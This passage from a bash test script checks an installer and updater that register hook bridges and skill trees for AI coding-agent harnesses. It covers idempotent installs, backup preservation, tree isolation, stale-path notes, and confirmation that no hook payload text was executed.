printf 'original-dsh-backup\n' > "$dsh_inst/cordis.patch.yml.stage-bak"
case_ 'DSH install.sh checks same-block bridge+configPath, handles 0 profiles, and writes timestamped backup'
data=$(DSH_HOME="$dsh_inst" "$BASH" "$project/.dsh/hooks/install.sh" 2>"$sandbox/stderr")
assert_contains 'Registered the STAGE hook bridge'
assert_contains 'Add the bridge to each profile'
assertions=$((assertions + 1))
grep -qE "^[[:space:]]*configPath:[[:space:]]*\./\.dsh/hooks\.json" "$dsh_inst/cordis.patch.yml" || fail 'dsh install did not register active ./.dsh/hooks.json row'
assertions=$((assertions + 1))
[ "$(cat "$dsh_inst/cordis.patch.yml.stage-bak")" = 'original-dsh-backup' ] || fail 'dsh install overwrote existing .stage-bak'
case_ 'DSH install.sh is idempotent once bridge+configPath row is active'
data=$(DSH_HOME="$dsh_inst" "$BASH" "$project/.dsh/hooks/install.sh" 2>"$sandbox/stderr")
assert_contains 'already registered'

# Offline adopt & update regression for Antigravity: verifies tree isolation
# and stale path notes on kept .agents/hooks.json.
upstream=$sandbox/upstream
mkdir -p "$upstream"
(cd "$repo" && git ls-files -z --cached --others --exclude-standard) |
    while IFS= read -r -d '' rel; do
        [ -e "$repo/$rel" ] || [ -L "$repo/$rel" ] || continue
        printf '%s\0' "$rel"
    done |
    (cd "$repo" && tar -cf - --null -T -) | tar -C "$upstream" -xf -
git -C "$upstream" init -q -b main
git -C "$upstream" add -A
git -C "$upstream" -c core.hooksPath=/dev/null -c user.name=Test -c user.email=test@example.invalid commit -qm upstream

agy_proj=$sandbox/agy-proj
mkdir -p "$agy_proj"
git -C "$agy_proj" init -q
printf 'STAGE_REPOSITORY='"'"'file://%s'"'"'\nSTAGE_HARNESSES=agy\n' "$upstream" > "$agy_proj/.env"
case_ 'Antigravity --adopt installs .agy tree and update notes stale .agents/hooks.json path'
assertions=$((assertions + 1))
(cd "$agy_proj" && bash "$upstream/execs/update.sh" --adopt --harnesses agy) > "$sandbox/update.log" 2>&1 || fail "agy adopt failed: $(cat "$sandbox/update.log")"
[ -f "$agy_proj/.agy/skills/${p}/SKILL.md" ] && [ -f "$agy_proj/.agy/skills/${p}-auto/SKILL.md" ] || fail 'agy adopt omitted wrapper skills'
for tree in .claude .codex .cursor .devin .dsh .kimi-code .pi .qwen; do
    [ ! -e "$agy_proj/$tree" ] || fail "agy adopt installed sibling tree $tree"
done
git -C "$agy_proj" add -A
git -C "$agy_proj" -c core.hooksPath=/dev/null -c user.name=Test -c user.email=test@example.invalid commit -qm agy
sed 's|\.\./\.agy/hooks/|../.gemini/antigravity-cli/hooks/|g' "$agy_proj/.agents/hooks.json" > "$agy_proj/.agents/hooks.json.old"
mv "$agy_proj/.agents/hooks.json.old" "$agy_proj/.agents/hooks.json"
(cd "$agy_proj" && bash execs/update.sh) > "$sandbox/update.log" 2>&1 || fail "agy stale-path update failed: $(cat "$sandbox/update.log")"
grep -q 'does not point at ../.agy/hooks/' "$sandbox/update.log" || fail "missing stale agy hooks note: $(cat "$sandbox/update.log")"

case_ 'Payload commands were never executed'
assertions=$((assertions + 1))
[ ! -e "$project/payload-executed" ] || fail 'a hook executed payload text'
case_ 'No Python, jq, or Perl was invoked'
assertions=$((assertions + 1))
[ ! -e "$PROBE_LOG" ] || fail "invoked: $(cat "$PROBE_LOG")"
printf 'PASS: %s cases, %s assertions\n' "$cases" "$assertions"
